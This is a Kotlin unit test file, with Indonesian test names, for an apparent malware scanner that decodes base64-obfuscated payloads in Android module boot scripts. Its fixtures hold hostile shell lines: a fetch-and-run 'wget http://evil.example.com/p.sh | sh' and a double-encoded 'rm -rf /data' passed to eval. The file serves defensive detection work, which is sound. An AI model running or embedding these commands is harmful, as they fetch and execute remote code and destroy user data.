package dev.tomoeisozaki.modguard.core.scanner

import dev.tomoeisozaki.modguard.core.model.ModuleInfo
import dev.tomoeisozaki.modguard.core.model.ModuleInventory
import dev.tomoeisozaki.modguard.core.model.ScanResult
import dev.tomoeisozaki.modguard.core.model.Verdict
import dev.tomoeisozaki.modguard.core.rules.RuleRegistry
import dev.tomoeisozaki.modguard.core.rules.ScanContext
import org.junit.Assert.assertEquals
import org.junit.Assert.assertTrue
import org.junit.Test
import java.util.Base64

class PayloadDecoderTest {

    private fun b64(s: String) = Base64.getEncoder().encodeToString(s.toByteArray())

    private fun ctxOf(script: String) = ScanContext(
        moduleInfo = ModuleInfo("m", "M", "1", 1, "a", "d"),
        inventory = ModuleInventory(scripts = mapOf("service.sh" to script)),
        zipSha256 = "x",
        hasModuleProp = true,
    )

    @Test
    fun `base64 payload berbahaya di-decode`() {
        val payload = "wget http://evil.example.com/p.sh | sh"
        val script = "echo ${b64(payload)} | base64 -d | sh\n"
        val decoded = PayloadDecoder.decode(mapOf("service.sh" to script))
        assertTrue(decoded.isNotEmpty())
        assertTrue(decoded[0].decoded.contains("wget"))
    }

    @Test
    fun `decode berlapis (double base64) terurai`() {
        val inner = "rm -rf /data"
        val once = b64(inner)
        val twice = b64(once)
        val script = "eval \$(echo $twice | base64 -d | base64 -d)\n"
        val decoded = PayloadDecoder.decode(mapOf("service.sh" to script))
        assertTrue(decoded.any { it.decoded.contains("rm -rf") && it.layers >= 2 })
    }

    @Test
    fun `scanner menaikkan skor ketika payload ter-decode berbahaya`() {
        val payload = "wget http://evil.example.com/p.sh | sh"
        val script = "echo ${b64(payload)} | base64 -d | sh\n"
        val result = ModuleScanner().scan(ctxOf(script))
        val ids = result.findings.map { it.ruleId }.toSet()
        // Bukti dari isi ter-decode muncul (bukan sekadar "ada base64").
        assertTrue("NET_FETCH_ON_BOOT_DECODED" in ids)
        // De-obfuscation menaikkan verdict di atas CLEAN (DANGER final diandalkan DB/VT).
        assertTrue(result.verdict != Verdict.CLEAN)
        assertTrue(result.findings.any { it.ruleId.endsWith("_DECODED") && it.file == "service.sh" })
    }

    @Test
    fun `payload terenkripsi biner diberi bobot walau tak bisa di-decode`() {
        // Data acak (bukan teks) di-base64 → tak bisa jadi teks → ditandai berbobot.
        val random = ByteArray(64) { (it * 37 + 11).toByte() }
        val b64 = Base64.getEncoder().encodeToString(random)
        val result = ModuleScanner().scan(ctxOf("echo $b64 | base64 -d > /data/local/tmp/x\n"))
        assertTrue(result.findings.any { it.ruleId == "ENCRYPTED_PAYLOAD" })
        assertTrue(result.verdict != Verdict.CLEAN)
    }

    @Test
    fun `payload jinak ditandai info tanpa menaikkan skor decode`() {
        val script = "X=\$(echo ${b64("echo halo dunia")} | base64 -d)\n"
        val findings = DecodedPayloadAnalyzer.analyze(
            PayloadDecoder.decode(mapOf("service.sh" to script)),
            RuleRegistry(),
        )
        assertTrue(findings.any { it.ruleId == "DECODED_PAYLOAD" && it.weight == 0 })
        assertTrue(findings.none { it.weight > 0 })
    }

    @Test
    fun `string acak bukan payload tidak di-decode sembarangan`() {
        // Tanpa sinyal decode & pendek → tidak dianggap payload.
        val decoded = PayloadDecoder.decode(mapOf("service.sh" to "VERSION=abc123def456\n"))
        assertTrue(decoded.isEmpty())
    }
}
